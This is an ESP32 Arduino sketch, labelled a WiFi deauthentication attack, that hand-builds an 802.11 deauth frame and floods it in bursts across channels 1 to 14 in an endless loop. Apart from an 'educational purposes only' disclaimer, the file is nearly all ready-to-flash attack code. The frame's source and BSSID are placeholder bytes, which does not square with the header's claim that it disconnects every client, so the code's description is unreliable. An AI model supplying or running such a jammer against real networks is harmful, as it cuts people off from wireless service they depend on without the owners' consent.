/*
  WiFi Deauthentication Attack
  
  This sketch demonstrates a WiFi deauthentication attack.
  It sends deauthentication packets to all clients on all channels, 
  forcing them to disconnect.

  **FOR EDUCATIONAL PURPOSES ONLY. DO NOT USE ON NETWORKS YOU DO NOT OWN.**
*/

#include "WiFi.h"
#include "esp_wifi.h"

// 802.11 deauthentication frame
uint8_t deauth_frame[] = {
  0xc0, 0x00, 0x00, 0x00,
  0xff, 0xff, 0xff, 0xff, 0xff, 0xff, // Destination: broadcast
  0xcc, 0xcc, 0xcc, 0xcc, 0xcc, 0xcc, // Source: arbitrary
  0xcc, 0xcc, 0xcc, 0xcc, 0xcc, 0xcc, // BSSID: arbitrary
  0x00, 0x00, 0x07, 0x00
};

void setup() {
  Serial.begin(115200);
  Serial.println("ESP32 Deauther Starting...");

  // Set ESP32 in AP + Station mode to allow for packet injection
  WiFi.mode(WIFI_AP_STA);
  WiFi.disconnect();
  delay(100);

  Serial.println("Setup done");
}

void loop() {
  Serial.println("Sending deauth packets on all channels...");

  // Hop through all WiFi channels
  for (int channel = 1; channel <= 14; channel++) {
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    Serial.print("Channel: ");
    Serial.println(channel);

    // Send a burst of deauth packets
    for (int i = 0; i < 100; i++) {
      esp_wifi_80211_tx(WIFI_IF_AP, deauth_frame, sizeof(deauth_frame), false);
    }
    delay(10); // Small delay between channel hops
  }
  delay(1000); // Wait a second before repeating
}
